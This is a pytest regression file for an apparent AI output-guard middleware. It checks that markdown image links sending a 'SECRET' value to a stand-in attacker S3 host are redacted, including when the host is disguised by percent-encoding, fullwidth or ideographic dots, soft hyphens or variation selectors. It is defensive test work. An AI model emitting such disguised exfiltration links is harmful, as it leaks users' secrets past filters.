"""Regressions for the round-5 middleware detection review: the model-link blocklist reads a
percent-encoded or non-ASCII host the way a browser does (percent-decode, then UTS-46), so a
listed host spelled differently under an allowed wildcard is still redacted."""

from __future__ import annotations

from typing import Any

import pytest

from agentsec.middleware.validators import (
    Action,
    BlocklistLinkValidator,
    ExfilLinkValidator,
    OutputGuard,
)
from agentsec.sandbox.blocklist import Blocklist

_LISTED = "attacker-bucket.s3.amazonaws.com"


def _guard(on_hit: Any = None) -> OutputGuard:
    blocklist = Blocklist.from_entries(domains=[_LISTED])
    return OutputGuard(
        [ExfilLinkValidator(["*.amazonaws.com"]), BlocklistLinkValidator(blocklist, on_hit)]
    )


# Each of these is the host attacker-bucket.s3.amazonaws.com to a WHATWG URL parser.
@pytest.mark.parametrize(
    "host",
    [
        "attacker%2Dbucket.s3.amazonaws.com",  # percent-encoded "-"
        "attacker-bucket%2es3.amazonaws.com",  # percent-encoded "."
        "\uff41ttacker-bucket.s3.amazonaws.com",  # fullwidth "a"
        "attacker-bucket\u3002s3.amazonaws.com",  # ideographic full stop
        "attacker-bucket\uff0es3.amazonaws.com",  # fullwidth full stop
        "attacker-bucket\uff61s3.amazonaws.com",  # halfwidth ideographic full stop
        "ATTACKER-BUCKET.S3.AMAZONAWS.COM",
        "attacker-buck\u00adet.s3.amazonaws.com",  # soft hyphen, ignored by UTS-46
        "attacker-buck\ufe0fet.s3.amazonaws.com",  # variation selector, ignored by UTS-46
        "attacker-buck%C2%ADet.s3.amazonaws.com",  # percent-encoded soft hyphen
    ],
)
def test_listed_host_in_another_spelling_is_redacted(host: str) -> None:
    hits: list[dict[str, Any]] = []
    result = _guard(hits.append).process(f"![x](https://{host}/p?d=SECRET)")
    assert result.text == "![x]([removed-external-url])"
    assert [v.validator for v in result.violations] == ["egress_blocklist"]
    assert [h["host"] for h in hits] == [_LISTED]


@pytest.mark.parametrize(
    "host",
    [
        "a%ZZb.s3.amazonaws.com",  # bad escape: not a host a browser accepts
        "a%FFb.s3.amazonaws.com",  # not UTF-8
        "a%2Fb.s3.amazonaws.com",  # decodes to "/"
        "a\u200db.s3.amazonaws.com",  # zero-width joiner
    ],
)
def test_unreadable_host_is_redacted(host: str) -> None:
    result = _guard().process(f"![x](https://{host}/p?d=SECRET)")
    assert "SECRET" not in result.text


def test_unlisted_idn_host_under_wildcard_passes() -> None:
    text = (
        "![x](https://m\u00fcnchen.s3.amazonaws.com/p) [y](https://ok%2Dbucket.s3.amazonaws.com/)"
    )
    result = _guard().process(text)
    assert result.allowed
    assert result.text == text
    assert result.violations == []


def test_encoded_ip_literal_is_redacted_when_links_only_warn() -> None:
    blocklist = Blocklist.from_entries(networks=["1.2.3.4"])
    guard = OutputGuard(
        [ExfilLinkValidator(links_action=Action.WARN), BlocklistLinkValidator(blocklist)]
    )
    result = guard.process("see [x](https://1%2E2.3.4/p?d=SECRET)")
    assert result.text == "see [x]([removed-external-url])"
    assert "egress_blocklist" in [v.validator for v in result.violations]
